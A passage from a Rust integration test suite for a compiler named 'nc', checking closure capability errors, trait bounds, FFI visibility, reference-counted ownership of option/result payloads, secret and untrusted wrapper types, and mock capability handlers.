    assert_eq!(lines, vec!["42", "12", "132", "42", "0"], "unexpected output: {:?}", lines);

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn v29_closures_static_purity_and_mut_capture_checks() {
    let cases = [
        (
            "purity_leak",
            r#"mod pure_leak
pub fn main() -> i64 uses [IO] {
    let f = fn(x: i64) -> i64 {
        print_i64(x)
        return x
    }
    return f(1)
}
"#,
            "E204_MISSING_CAPABILITY",
        ),
        (
            "cap_escape",
            r#"mod cap_esc
pub fn main() -> i64 uses [IO] {
    let f = fn(x: i64) -> i64 uses [FS.Read] {
        return x
    }
    return f(1)
}
"#,
            "E239_CLOSURE_CAP_ESCAPE",
        ),
        (
            "mut_capture",
            r#"mod mut_cap
pub fn main() -> i64 {
    let mut k: i64 = 10
    let f = fn(x: i64) -> i64 {
        return x + k
    }
    k = 20
    return f(5)
}
"#,
            "E256_CLOSURE_MUT_CAPTURE",
        ),
    ];

    for (name, src, expected) in cases {
        let tmp = std::env::temp_dir().join(format!("nc_v29_closure_{name}_{}.nc", std::process::id()));
        std::fs::write(&tmp, src).unwrap();
        let chk = Command::new(nc_bin()).args(["check", tmp.to_str().unwrap()]).output().unwrap();
        let stderr = String::from_utf8_lossy(&chk.stderr);
        assert!(!chk.status.success(), "{name}: expected check failure");
        assert!(stderr.contains(expected), "{name}: expected {expected}, got:\n{stderr}");
        let _ = std::fs::remove_file(&tmp);
    }
}

#[test]
fn v29_trait_bounds_and_self_signature() {
    let dir = std::env::temp_dir().join(format!("nc_v29_traits_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();

    // 1. Positive case: Self in trait methods + bounded generics [T: Ord + Show]
    let ok_src = dir.join("bounds_ok.nc");
    let ok_bin = dir.join("bounds_ok_bin");
    std::fs::write(
        &ok_src,
        r#"mod bounds_ok

struct Score {
    val: i64,
}

trait Ord {
    fn cmp(a: Self, b: Self) -> i64
}

trait Show {
    fn show(x: Self) -> str
}

impl Ord for Score {
    fn cmp(a: Score, b: Score) -> i64 {
        return a.val - b.val
    }
}

impl Show for Score {
    fn show(x: Score) -> str {
        return i64_to_str(x.val)
    }
}

fn max_of[T: Ord](a: T, b: T) -> T {
    if a.cmp(b) >= 0 {
        return a
    }
    return b
}

fn show_max[T: Ord + Show](a: T, b: T) -> str {
    let m: T = max_of(a, b)
    return m.show()
}

pub fn main() -> i64 uses [IO] {
    let s1: Score = Score { val: 15 }
    let s2: Score = Score { val: 42 }
    let best: Score = max_of(s1, s2)
    print_i64(best.val)
    print(show_max(s1, s2))
    return 0
}
"#,
    )
    .unwrap();

    let build = Command::new(nc_bin())
        .args(["build", ok_src.to_str().unwrap(), "-o", ok_bin.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        build.status.success(),
        "bounds_ok build failed:\nstdout: {}\nstderr: {}",
        String::from_utf8_lossy(&build.stdout),
        String::from_utf8_lossy(&build.stderr)
    );
    let run = Command::new(&ok_bin).output().unwrap();
    assert!(run.status.success());
    let lines: Vec<&str> = std::str::from_utf8(&run.stdout).unwrap().lines().collect();
    assert_eq!(lines, vec!["42", "42"]);

    // 2. Negative case: missing trait bound impl -> E260_TRAIT_BOUND_NOT_SATISFIED
    let bad_src = dir.join("bounds_bad.nc");
    std::fs::write(
        &bad_src,
        r#"mod bounds_bad

struct NoOrd {
    val: i64,
}

trait Ord {
    fn cmp(a: Self, b: Self) -> i64
}

fn pick_first[T: Ord](a: T, b: T) -> T {
    return a
}

pub fn main() -> i64 {
    let x: NoOrd = NoOrd { val: 1 }
    let y: NoOrd = NoOrd { val: 2 }
    let z: NoOrd = pick_first(x, y)
    return z.val
}
"#,
    )
    .unwrap();
    let chk = Command::new(nc_bin()).args(["check", bad_src.to_str().unwrap()]).output().unwrap();
    let stderr = String::from_utf8_lossy(&chk.stderr);
    assert!(!chk.status.success(), "expected bounds_bad to fail");
    assert!(
        stderr.contains("E260_TRAIT_BOUND_NOT_SATISFIED"),
        "expected E260_TRAIT_BOUND_NOT_SATISFIED, got:\n{stderr}"
    );

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn imported_private_extern_fn_links_to_its_c_symbol() {
    let dir = std::env::temp_dir().join(format!("nc_extern_import_{}", std::process::id()));
    std::fs::create_dir_all(&dir).unwrap();
    std::fs::write(
        dir.join("cmath.nc"),
        "mod cmath\nextern fn fabs(x: f64) -> f64 uses [FFI]\npub fn magnitude(x: f64) -> f64 uses [FFI] { return fabs(x) }\n",
    )
    .unwrap();
    let main = dir.join("main.nc");
    std::fs::write(
        &main,
        "mod main\nimport cmath\npub fn main() uses [IO, FFI] { print_f64(magnitude(-2.5)) }\n",
    )
    .unwrap();
    let run = Command::new(nc_bin()).args(["run", main.to_str().unwrap()]).output().unwrap();

    std::fs::write(
        &main,
        "mod main\nimport cmath\npub fn main() uses [IO, FFI] { print_f64(fabs(-2.5)) }\n",
    )
    .unwrap();
    let private = Command::new(nc_bin()).args(["check", main.to_str().unwrap()]).output().unwrap();
    let _ = std::fs::remove_dir_all(&dir);

    assert!(run.status.success(), "stderr:\n{}", String::from_utf8_lossy(&run.stderr));
    assert!(stdout_norm(&run).starts_with("2.5"), "{}", stdout_norm(&run));
    assert!(!private.status.success(), "private extern fn must stay private to its module");
}

#[test]
fn unused_type_helpers_compile_under_strict_warnings() {
    let path = std::env::temp_dir().join(format!("nc_strict_helpers_{}.nc", std::process::id()));
    std::fs::write(
        &path,
        "mod strict\npub fn main() uses [IO] {\n    let xs: vec[i64] = [1, 2]\n    print_i64(xs.len())\n}\n",
    )
    .unwrap();
    let run = Command::new(nc_bin())
        .args(["emit-c", path.to_str().unwrap()])
        .output()
        .unwrap();
    let _ = std::fs::remove_file(&path);
    assert!(run.status.success(), "stderr:\n{}", String::from_utf8_lossy(&run.stderr));
    let c = stdout_norm(&run);
    let push = c.rfind("#pragma clang diagnostic push").expect("helper pragma push");
    let helper = c.rfind("NC_DEFINE_VEC(").expect("vec helper");
    let pop = c.rfind("#pragma clang diagnostic pop").expect("helper pragma pop");
    assert!(push < helper && helper < pop, "generated helpers must sit inside the pragma scope");
}

// The caller releases the payload of a returned opt/res, so a payload borrowed
// from a local container, a field or a parameter needs its own reference.
#[test]
fn returned_opt_res_payloads_own_their_reference() {
    let path = std::env::temp_dir().join(format!("nc_escaping_payload_{}.nc", std::process::id()));
    std::fs::write(
        &path,
        r##"mod escaping

struct Pair { left: str, right: str }

fn some_index(t: str) -> opt[str] {
    let parts = str_split(t, ".")
    return Some(parts[1])
}

fn ok_index(t: str) -> res[str, str] {
    let parts = str_split(t, ".")
    return Ok(parts[1])
}

fn err_index(t: str) -> res[str, str] {
    let parts = str_split(t, ".")
    return Err(parts[1])
}

fn some_field(t: str) -> opt[str] {
    let pair = Pair { left: str_concat(t, "-l"), right: str_concat(t, "-r") }
    return Some(pair.right)
}

fn some_param(t: str) -> opt[str] {
    return Some(t)
}

fn some_binding(t: str) -> opt[str] {
    match some_index(t) {
        Some(part) => return Some(part),
        None => return None,
    }
}

fn some_arm(t: str) -> opt[str] {
    return match some_index(t) {
        Some(part) => Some(part),
        None => None,
    }
}

fn shadowed(t: str, use_loop: bool) -> opt[str] {
    let part = str_concat(t, "-outer")
    if use_loop {
        for part in str_split(t, ".") {
            return Some(part)
        }
    }
    match some_index(t) {
        Some(part) => return Some(part),
        None => return Some(part),
    }
}

fn shadowed_plain(t: str) -> str {
    let part = str_concat(t, "-outer")
    let parts = str_split(t, ".")
    for part in parts {
        return part
    }
    return part
}

fn from_closure(t: str) -> opt[str] {
    match some_index(t) {
        Some(part) => {
            let again = fn() -> opt[str] { return Some(part) }
            match again() {
                Some(first) => { if str_len(first) == 0 { return None } }
                None => { return None }
            }
            return again()
        }
        None => return None,
    }
}

// Reuses freed blocks of the same size, so a dangling payload changes.
fn churn(t: str) -> i64 {
    let a = str_concat(t, "#")
    let b = str_split(a, ".")
    let c = str_concat(b[1], "!")
    return str_len(c)
}

fn show(got: opt[str], t: str) uses [IO] {
    let n = churn(t)
    match got {
        Some(v) => print(v),
        None => print_i64(n),
    }
}

pub fn main() uses [IO] {
    let t = str_concat("head-segment-0123456789.", "tail-segment-0123456789")
    show(some_index(t), t)
    show(some_field("pair"), t)
    show(some_binding(t), t)
    show(some_arm(t), t)
    show(shadowed(t, true), t)
    show(shadowed(t, false), t)
    show(from_closure(t), t)
    let plain = shadowed_plain(t)
    print_i64(churn(t))
    print(plain)
    match ok_index(t) {
        Ok(v) => { print_i64(churn(t)) print(v) }
        Err(e) => print(e),
    }
    match err_index(t) {
        Ok(v) => print(v),
        Err(e) => { print_i64(churn(t)) print(e) }
    }
    match some_param(t) {
        Some(v) => print(v),
        None => print("none"),
    }
    // Still valid after the match above released its own reference.
    print_i64(churn(t))
    print(t)
}
"##,
    )
    .unwrap();
    let emitted = Command::new(nc_bin())
        .args(["emit-c", path.to_str().unwrap()])
        .output()
        .unwrap();
    let run = Command::new(nc_bin())
        .args(["run", "--no-manifest", path.to_str().unwrap()])
        .output()
        .unwrap();
    let _ = std::fs::remove_file(&path);
    assert!(run.status.success(), "stderr:\n{}", String::from_utf8_lossy(&run.stderr));
    let tail = "tail-segment-0123456789";
    let head = "head-segment-0123456789";
    let whole = format!("{head}.{tail}");
    assert_eq!(
        stdout_norm(&run).trim(),
        format!("{tail}\npair-r\n{tail}\n{tail}\n{head}\n{tail}\n{tail}\n25\n{head}\n25\n{tail}\n25\n{tail}\n{whole}\n25\n{whole}")
    );

    // Reading freed memory can still print the right text, so check the C too.
    let c = stdout_norm(&emitted);
    for retained in [
        "nc_opt_str_some(nc_str_inc(nc_vec_str_at(",
        "nc_res_str_str_ok(nc_str_inc(nc_vec_str_at(",
        "nc_res_str_str_err(nc_str_inc(nc_vec_str_at(",
        "nc_opt_str_some(nc_str_inc((pair).right))",
        "nc_opt_str_some(nc_str_inc(t))",
        " = nc_opt_str_some(nc_str_inc(part));",
    ] {
        assert!(c.contains(retained), "missing `{retained}` in:\n{c}");
    }
}

// opt/res values own their payload like str and vec do. The sanitizer job runs
// this under ASan and LSan, which report a stale read, a double free or a leak.
#[test]
fn opt_res_locals_own_and_release_their_payload() {
    let path = std::env::temp_dir().join(format!("nc_opt_res_locals_{}.nc", std::process::id()));
    std::fs::write(
        &path,
        r##"mod owned

struct Rec { name: opt[str], out: res[str, str] }

enum Msg { Text(str), Empty }

fn via_let(t: str) -> opt[str] {
    let parts = str_split(t, ".")
    let r = Some(parts[1])
    return r
}

fn via_let_res(t: str, bad: bool) -> res[str, str] {
    let parts = str_split(t, ".")
    let mut r: res[str, str] = Ok(parts[0])
    if bad {
        r = Err(parts[1])
    }
    return r
}

fn owned_local(t: str) -> opt[str] {
    let p = str_concat(t, "+")
    let r = Some(p)
    let q = r
    return q
}

fn unused(t: str) -> i64 {
    let p = str_concat(t, "+")
    let a = Some(p)
    let b = via_let(t)
    let c = via_let_res(t, true)
    return 1
}

fn from_get(t: str) -> opt[str] {
    let parts = str_split(t, ".")
    return parts.get(1)
}

fn from_get_let(t: str) -> opt[str] {
    let mut m: map[str, str] = map[str, str]()
    m.set("k", str_concat(t, "=v"))
    let hit = m.get("k")
    return hit
}

fn rec(t: str) -> Rec {
    let parts = str_split(t, ".")
    let o = Some(parts[0])
    return Rec { name: o, out: Err(parts[1]) }
}

fn list(t: str) -> vec[opt[str]] {
    let parts = str_split(t, ".")
    let mut xs = [Some(parts[0]), None]
    xs.push(Some(parts[1]))
    return xs
}

fn msg(t: str) -> Msg {
    let parts = str_split(t, ".")
    return Msg.Text(parts[1])
}

fn try_err(t: str) -> res[str, str] {
    let r = via_let_res(t, true)
    let v = r?
    return Ok(v)
}

fn try_ok(t: str) -> res[str, str] {
    let r = via_let_res(t, false)
    let v = r?
    return Ok(v)
}

fn early(t: str) -> str {
    for p in str_split(t, ".") {
        match via_let(t) {
            Some(x) => { if str_len(p) > 0 { return x } }
            None => {}
        }
    }
    return "none"
}

fn arg(o: opt[str]) -> str {
    match o {
        Some(x) => return x,
        None => return "none",
    }
}

fn pass(o: opt[str]) -> opt[str] {
    return o
}

fn churn(t: str) -> i64 {
    let a = str_concat(t, "#")
    let b = str_split(a, ".")
    let c = str_concat(b[1], "!")
    return str_len(c)
}

fn show(got: opt[str], t: str) uses [IO] {
    let n = churn(t)
    match got {
        Some(v) => print(v),
        None => print_i64(n),
    }
}

fn show_res(got: res[str, str], t: str) uses [IO] {
    print_i64(churn(t))
    match got {
        Ok(v) => print(str_concat("ok ", v)),
        Err(e) => print(str_concat("err ", e)),
    }
}

fn body() uses [IO] {
    let t = str_concat("head-segment-0123456789.", "tail-segment-0123456789")
    show(via_let(t), t)
    show_res(via_let_res(t, false), t)
    show_res(via_let_res(t, true), t)
    show(owned_local(t), t)
    print_i64(unused(t))
    show(from_get(t), t)
    show(from_get_let(t), t)
    let r = rec(t)
    show(r.name, t)
    show_res(r.out, t)
    let xs = list(t)
    show(xs[0], t)
    show(xs[2], t)
    show_res(try_err(t), t)
    show_res(try_ok(t), t)
    print(early(t))
    print(arg(Some(str_concat(t, "-arg"))))
    show(pass(Some(t)), t)
    let mut o = Some(t)
    let mut i = 0
    while i < 3 {
        o = Some(str_concat(t, "-loop"))
        i = i + 1
    }
    show(o, t)
    match msg(t) {
        Msg.Text(x) => print(x),
        Msg.Empty => print("empty"),
    }
}

pub fn main() uses [IO] {
    body()
}
"##,
    )
    .unwrap();
    let run = Command::new(nc_bin())
        .args(["run", "--no-manifest", path.to_str().unwrap()])
        .output()
        .unwrap();
    let _ = std::fs::remove_file(&path);
    assert!(run.status.success(), "stderr:\n{}", String::from_utf8_lossy(&run.stderr));
    let expected = [
        "tail-segment-0123456789",
        "25",
        "ok head-segment-0123456789",
        "25",
        "err tail-segment-0123456789",
        "head-segment-0123456789.tail-segment-0123456789+",
        "1",
        "tail-segment-0123456789",
        "head-segment-0123456789.tail-segment-0123456789=v",
        "head-segment-0123456789",
        "25",
        "err tail-segment-0123456789",
        "head-segment-0123456789",
        "tail-segment-0123456789",
        "25",
        "err tail-segment-0123456789",
        "25",
        "ok head-segment-0123456789",
        "tail-segment-0123456789",
        "head-segment-0123456789.tail-segment-0123456789-arg",
        "head-segment-0123456789.tail-segment-0123456789",
        "head-segment-0123456789.tail-segment-0123456789-loop",
        "tail-segment-0123456789",
    ];
    assert_eq!(stdout_norm(&run).trim().lines().collect::<Vec<_>>(), expected);
}

// Covers enum payloads, reassigning a variable while it is being matched, and
// locals shared with threads. Also runs in the sanitizer job.
#[test]
fn enum_match_and_spawn_values_own_their_payload() {
    let path = std::env::temp_dir().join(format!("nc_enum_owner_{}.nc", std::process::id()));
    std::fs::write(
        &path,
        r##"mod en

enum Msg { Text(str), Many(vec[str]), Empty }

struct Env { msg: Msg, id: i64 }

fn make(t: str, many: bool) -> Msg {
    let parts = str_split(t, ".")
    let m = Msg.Text(parts[1])
    if many {
        return Msg.Many(parts)
    }
    return m
}

fn swap(t: str) uses [IO] {
    let mut m = make(t, false)
    match m {
        Msg.Text(x) => {
            m = Msg.Text(str_concat(t, "-new"))
            print_i64(str_len(str_concat(t, "#")))
            print(x)
        }
        Msg.Many(xs) => print_i64(xs.len()),
        Msg.Empty => print("empty"),
    }
    let mut o = Some(str_concat(t, "-first"))
    match o {
        Some(x) => {
            o = None
            print_i64(str_len(str_concat(t, "-fresh")))
            print(x)
        }
        None => print("none"),
    }
}

fn work(o: opt[str], s: str) {
    match o {
        Some(x) => { if !str_eq(x, s) { exit_bad() } }
        None => exit_bad(),
    }
}

fn exit_bad() -> i64 {
    let xs: vec[i64] = [1]
    return xs[5]
}

fn threads(t: str) {
    let mut i = 0
    while i < 20 {
        scope {
            let s = str_concat(t, "-thread")
            let mut o = Some(s)
            spawn work(o, s)
            o = Some(str_concat(t, "-other"))
            spawn work(Some(str_concat(t, "-x")), str_concat(t, "-x"))
            if i == 15 { break }
        }
        i = i + 1
    }
}

fn show(m: Msg) uses [IO] {
    match m {
        Msg.Text(x) => print(x),
        Msg.Many(xs) => print(xs[0]),
        Msg.Empty => print("empty"),
    }
}

fn body() uses [IO] {
    let t = str_concat("head-segment-0123456789.", "tail-segment-0123456789")
    show(make(t, false))
    show(make(t, true))
    let e = Env { msg: make(t, true), id: 7 }
    show(e.msg)
    let ms = [make(t, false), Msg.Empty]
    show(ms[0])
    show(ms[1])
    swap(t)
    threads(t)
}

pub fn main() uses [IO] {
    body()
}
"##,
    )
    .unwrap();
    let run = Command::new(nc_bin())
        .args(["run", "--no-manifest", path.to_str().unwrap()])
        .output()
        .unwrap();
    let _ = std::fs::remove_file(&path);
    assert!(run.status.success(), "stderr:\n{}", String::from_utf8_lossy(&run.stderr));
    let expected = [
        "tail-segment-0123456789",
        "head-segment-0123456789",
        "head-segment-0123456789",
        "tail-segment-0123456789",
        "empty",
        "48",
        "tail-segment-0123456789",
        "53",
        "head-segment-0123456789.tail-segment-0123456789-first",
    ];
    assert_eq!(stdout_norm(&run).trim().lines().collect::<Vec<_>>(), expected);
}

// Covers secret/untrusted/canary/uncertain payloads and a closure shared by
// several threads. Also runs in the sanitizer job.
#[test]
fn wrapper_values_and_shared_closures_own_their_payload() {
    let path = std::env::temp_dir().join(format!("nc_wrap_owner_{}.nc", std::process::id()));
    std::fs::write(
        &path,
        r##"mod wr

struct Box { note: untrusted[str], id: i64 }

fn taint(t: str) -> untrusted[str] {
    let parts = str_split(t, ".")
    let u = untrusted(parts[1])
    return u
}

fn direct(t: str) -> untrusted[str] {
    let parts = str_split(t, ".")
    return untrusted(parts[0])
}

fn key(t: str) -> secret[str] {
    let parts = str_split(t, ".")
    let k = secret(parts[1])
    return k
}

fn lure(t: str) -> canary[str] {
    let parts = str_split(t, ".")
    let c = canary(parts[0])
    return c
}

fn guess(t: str, conf: f64) -> uncertain[str] {
    let parts = str_split(t, ".")
    let g = uncertain(parts[1], conf)
    return g
}

fn plain(t: str) -> str {
    let u = taint(t)
    return trust(u)
}

fn pass(u: untrusted[str]) -> untrusted[str] {
    return u
}

fn from_match(o: opt[str]) -> untrusted[str] {
    let mut u = untrusted("none")
    match o {
        Some(x) => { u = untrusted(x) }
        None => { u = untrusted("missing") }
    }
    return u
}

fn maybe(t: str, ok: bool) -> res[untrusted[str], str] {
    if ok {
        return Ok(taint(t))
    }
    return Err(str_concat(t, "-bad"))
}

fn chain(t: str, ok: bool) -> res[str, str] {
    let u = maybe(t, ok)?
    return Ok(str_concat(trust(u), "!"))
}

fn show(r: res[str, str]) uses [IO] {
    match r {
        Ok(v) => print(v),
        Err(e) => print(e),
    }
}

fn run(f: fn(i64) -> i64, want: i64) {
    let mut i = 0
    while i < 200 {
        let g = f
        if g(i) != i + want { exit_bad() }
        i = i + 1
    }
}

fn exit_bad() -> i64 {
    let xs: vec[i64] = [1]
    return xs[5]
}

fn closures(t: str) {
    let n = str_len(t)
    let add = fn(x: i64) -> i64 { return x + n }
    scope {
        spawn run(add, n)
        spawn run(add, n)
        spawn run(add, n)
        run(add, n)
    }
}

fn total(xs: vec[i64], x: i64) -> i64 {
    let ys = xs
    return x + ys[0] + ys.len()
}

fn shared_vec() -> i64 {
    let v = [3, 2, 1, 0]
    let mut seen = 0
    scope {
        let mut k = 0
        while k < 8 {
            spawn run(fn(x: i64) -> i64 { return total(v, x) }, 7)
            let copy = v
            seen = seen + copy.len()
            k = k + 1
        }
    }
    return seen + v.len()
}

fn check(k: secret[str], t: str) -> bool {
    let same = secret(str_concat(t, ""))
    return ct_eq(k, same)
}

fn body() uses [IO] {
    let t = str_concat("head-segment-0123456789.", "tail-segment-0123456789")
    print(trust(taint(t)))
    print(trust(direct(t)))
    print(plain(t))
    print(declassify(key(t)))
    let k = key(t)
    let k2 = k
    print(declassify(k2))
    print_bool(check(k, "tail-segment-0123456789"))
    print_bool(check(k, "other"))
    let c = lure(t)
    let c2 = c
    match settle(guess(t, 0.9), 0.5) {
        Some(v) => print(v),
        None => print("unsure"),
    }
    match settle(guess(t, 0.1), 0.5) {
        Some(v) => print(v),
        None => print("unsure"),
    }
    print(trust(pass(taint(t))))
    print(trust(from_match(Some(str_concat(t, "-m")))))
    show(chain(t, true))
    show(chain(t, false))
    let b = Box { note: taint(t), id: 3 }
    print(trust(b.note))
    let us = [taint(t), direct(t)]
    print(trust(us[1]))
    let mut u = taint(t)
    let mut i = 0
    while i < 3 {
        u = untrusted(str_concat(trust(u), "+"))
        i = i + 1
    }
    print(trust(u))
    closures(t)
    print_i64(shared_vec())
}

pub fn main() uses [IO] {
    body()
}
"##,
    )
    .unwrap();
    let run = Command::new(nc_bin())
        .args(["run", "--no-manifest", path.to_str().unwrap()])
        .output()
        .unwrap();
    let emitted = Command::new(nc_bin())
        .args(["emit-c", path.to_str().unwrap()])
        .output()
        .unwrap();
    let _ = std::fs::remove_file(&path);
    assert!(run.status.success(), "stderr:\n{}", String::from_utf8_lossy(&run.stderr));
    let expected = [
        "tail-segment-0123456789",
        "head-segment-0123456789",
        "tail-segment-0123456789",
        "tail-segment-0123456789",
        "tail-segment-0123456789",
        "true",
        "false",
        "tail-segment-0123456789",
        "unsure",
        "tail-segment-0123456789",
        "head-segment-0123456789.tail-segment-0123456789-m",
        "tail-segment-0123456789!",
        "head-segment-0123456789.tail-segment-0123456789-bad",
        "tail-segment-0123456789",
        "head-segment-0123456789",
        "tail-segment-0123456789+++",
        "36",
    ];
    assert_eq!(stdout_norm(&run).trim().lines().collect::<Vec<_>>(), expected);

    // Wiping a secret clears its pointer, so the release has to come first.
    let c = stdout_norm(&emitted);
    assert!(c.contains("nc_secret_str_dec(nc_secret_str w) { nc_str_dec_wipe(w.value); }"));
    let body = &c[c.rfind("nc_fn_body(void)").expect("body is emitted")..];
    let release = body.find("nc_secret_str_dec(k);").expect("secret is released");
    let wipe = body.find("nc_zeroize(&k, sizeof(k));").expect("secret is wiped");
    assert!(release < wipe);
}

#[test]
fn rc_call_result_temps_are_released_when_passed_or_projected() {
    // Owned call results used directly as an argument or a field base are released after the
    // statement. Each of these loop bodies leaked before that was done.
    let src = r#"
mod rc_call_temps
struct N {
    json: str,
    next: i64,
}
fn mk(s: str) -> str {
    return str_concat(s, "")
}
fn h(n: N) -> i64 {
    return n.next
}
fn h_parts(parts: vec[str]) -> i64 {
    return parts.len()
}
fn make_n() -> N {
    return N { json: mk("b"), next: 2 }
}
pub fn main() uses [IO] {
    let mut i: i64 = 0
    while i < 3 {
        let a: i64 = h(N { json: mk("a"), next: 1 })
        let b: str = make_n().json
        let c: i64 = h_parts(str_split(mk("a b"), " "))
        let d: vec[str] = str_split(str_join(str_split("a b", " "), "-"), "-")
        i = i + 1
    }
    print_i64(rc_live())
    print_i64(str_rc_live())
}
"#;
    let tmp = std::env::temp_dir().join(format!("nc_rc_call_temps_{}.nc", std::process::id()));
    std::fs::write(&tmp, src).unwrap();
    let run = Command::new(nc_bin())
        .args(["run", tmp.to_str().unwrap()])
        .output()
        .unwrap();
    let _ = std::fs::remove_file(&tmp);
    assert!(
        run.status.success(),
        "stderr:\n{}",
        String::from_utf8_lossy(&run.stderr)
    );
    assert_eq!(
        stdout_norm(&run).trim().lines().collect::<Vec<_>>(),
        vec!["0", "0"]
    );
}

#[test]
fn rc_call_temps_across_control_flow_and_spawn_are_released() {
    // Covers early return, `?`, `if`/`while` conditions, `&&`/`||` short circuits, closures,
    // and a spawn argument. The callees return or store their arguments, so a release that
    // was too early would show up as a use-after-free or a double free.
    let src = r#"
mod rc_call_temps_flow
struct N {
    json: str,
    next: i64,
}
struct Holder {
    items: vec[i64],
}
fn mk(s: str) -> str {
    return str_concat(s, "")
}
fn mkv(n: i64) -> vec[i64] {
    let v: vec[i64] = [n, n]
    return v
}
fn mkn(s: str, n: i64) -> N {
    return N { json: s, next: n }
}
fn h(n: N) -> i64 {
    return n.next
}
fn noisy(s: str) -> str uses [IO] {
    print("noisy")
    return str_concat(s, "")
}
fn vlen(v: vec[i64]) -> i64 {
    return v.len()
}
fn keepv(v: vec[i64]) -> vec[i64] {
    return v
}
fn wrap(v: vec[i64]) -> Holder {
    return Holder { items: v }
}
fn check(n: i64) -> res[i64, str] {
    if n < 0 {
        return Err("neg")
    }
    return Ok(n)
}
fn early(flag: bool) -> i64 {
    if flag {
        return h(N { json: mk("e"), next: 7 })
    }
    return vlen(mkv(1))
}
fn tryit(n: i64) -> res[i64, str] {
    let v: i64 = check(vlen(keepv(mkv(n))) - n)?
    return Ok(v)
}
fn sc_and(flag: bool) -> bool uses [IO] {
    return flag && h(N { json: noisy("x"), next: 1 }) == 1
}
fn sc_or(flag: bool) -> bool uses [IO] {
    return flag || h(N { json: noisy("y"), next: 0 }) == 1
}
fn apply(cb: fn(i64) -> i64, x: i64) -> i64 {
    return cb(x)
}
fn worker(n: i64) uses [IO] {
    print_i64(n)
}
fn closure_and_vec() -> i64 {
    let w: vec[i64] = keepv(mkv(4))
    let base: i64 = vlen(mkv(2))
    let f: fn(i64) -> i64 = fn(x: i64) -> i64 { return x + base }
    return vlen(w) * 100 + f(10)
}
pub fn main() uses [IO] {
    print_i64(early(true))
    print_i64(early(false))
    match tryit(1) {
        Ok(v) => print_i64(v),
        Err(e) => print(e),
    }
    match tryit(3) {
        Ok(v) => print_i64(v),
        Err(e) => print(e),
    }
    if sc_and(false) {
        print("and_true")
    }
    if sc_and(true) {
        print("and_true2")
    }
    if sc_or(true) {
        print("or_true")
    }
    if sc_or(false) {
        print("or_true2")
    }
    if h(mkn(mk("c"), 1)) == 1 {
        print("cond")
    }
    let mut k: i64 = 0
    while h(mkn(mk("w"), k)) < 2 {
        k = k + 1
    }
    print_i64(k)
    print_i64(closure_and_vec())
    print_i64(wrap(mkv(2)).items.len())
    print_i64(apply(fn(x: i64) -> i64 { return x * 2 }, 5))
    scope {
        spawn worker(h(N { json: mk("s"), next: 9 }))
    }
    print_i64(rc_live())
    print_i64(str_rc_live())
}
"#;
    let tmp = std::env::temp_dir().join(format!("nc_rc_call_flow_{}.nc", std::process::id()));
    std::fs::write(&tmp, src).unwrap();
    let run = Command::new(nc_bin())
        .args(["run", tmp.to_str().unwrap()])
        .output()
        .unwrap();
    let _ = std::fs::remove_file(&tmp);
    assert!(
        run.status.success(),
        "stderr:\n{}",
        String::from_utf8_lossy(&run.stderr)
    );
    let expected = vec![
        "7",
        "2",
        "1",
        "neg",
        "noisy",
        "and_true2",
        "or_true",
        "noisy",
        "cond",
        "2",
        "212",
        "2",
        "10",
        "9",
        "0",
        "0",
    ];
    assert_eq!(
        stdout_norm(&run).trim().lines().collect::<Vec<_>>(),
        expected
    );
}

#[test]
fn mock_capability_handlers_discharge_and_restore_in_tests() {
    let dir = std::env::temp_dir().join(format!("nc_mock_caps_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();

    let src = dir.join("mock_test.nc");
    std::fs::write(
        &src,
        r#"mod mock_test

fn read_stamp() -> i64 uses [Clock] {
    return clock_now_ms()
}

fn load_greeting() -> str uses [Env, FS.Read] {
    let who: str = match env_get("WHO") {
        Some(v) => v,
        None => "world",
    }
    let prefix: str = match fs_read("/nonexistent/mocked.txt") {
        Ok(s) => s,
        Err(_) => "err",
    }
    return str_concat(prefix, who)
}

fn random_token() -> u64 uses [Crypto.Rng] {
    return csprng_u64()
}

fn test_mock_clock_and_nested_restore() {
    mock Clock {
        clock_now_ms: fn() -> i64 {
            return 1700000000000
        },
    } {
        assert_eq(read_stamp(), 1700000000000)
        mock Clock {
            clock_now_ms: fn() -> i64 {
                return 42
            },
        } {
            assert_eq(read_stamp(), 42)
        }
        assert_eq(read_stamp(), 1700000000000)
    }
}

fn test_mock_multi_cap_and_capture() {
    let expected_rng: u64 = 99999
    mock {
        env_get: fn(k: str) -> opt[str] {
            if str_eq(k, "WHO") {
                return Some("nc")
            }
            return None
        },
        fs_read: fn(p: str) -> res[str, str] {
            return Ok("hi-")
        },
        csprng_u64: fn() -> u64 {
            return expected_rng
        },
    } {
        assert(str_eq(load_greeting(), "hi-nc"))
        assert(random_token() == 99999)
    }
}
"#,
    )
    .unwrap();

    let test_run = Command::new(nc_bin())
        .args(["test", src.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(
        test_run.status.success(),
        "nc test failed:\nstdout:\n{}\nstderr:\n{}",
        stdout_norm(&test_run),
        String::from_utf8_lossy(&test_run.stderr)
    );
    let out = stdout_norm(&test_run);
    assert!(out.contains("passed=2, failed=0"), "unexpected test output:\n{}", out);

    // Unmocked capability inside mock block must still be rejected by static capability checker.
    let bad = dir.join("mock_bad.nc");
    std::fs::write(
        &bad,
        r#"mod mock_bad

fn needs_net() -> res[str, str] uses [Net.Http] {
    return http_get("http://example.com")
}

fn test_unmocked_net() {
    mock Clock {
        clock_now_ms: fn() -> i64 {
            return 1
        },
    } {
        let _r = needs_net()
    }
}
"#,
    )
    .unwrap();
    let bad_chk = Command::new(nc_bin())
        .args(["check", bad.to_str().unwrap()])
        .output()
        .unwrap();
    assert!(!bad_chk.status.success());
    assert!(
        String::from_utf8_lossy(&bad_chk.stderr).contains("E204_MISSING_CAPABILITY"),
        "expected E204_MISSING_CAPABILITY, got:\n{}",
        String::from_utf8_lossy(&bad_chk.stderr)
    );

    let _ = std::fs::remove_dir_all(&dir);
}

#[test]
fn fuzzer_shrinks_counterexamples_to_minimal_inputs() {
    let dir = std::env::temp_dir().join(format!("nc_fuzz_shrink_{}", std::process::id()));
    let _ = std::fs::remove_dir_all(&dir);
    std::fs::create_dir_all(&dir).unwrap();

    let src = dir.join("shrink.nc");
    std::fs::write(
        &src,
        r#"mod shrink_test

pub fn bounded_double(x: i64) -> i64
    pre x >= 0
    post(r) => r < 1000
{
    return x * 2
}

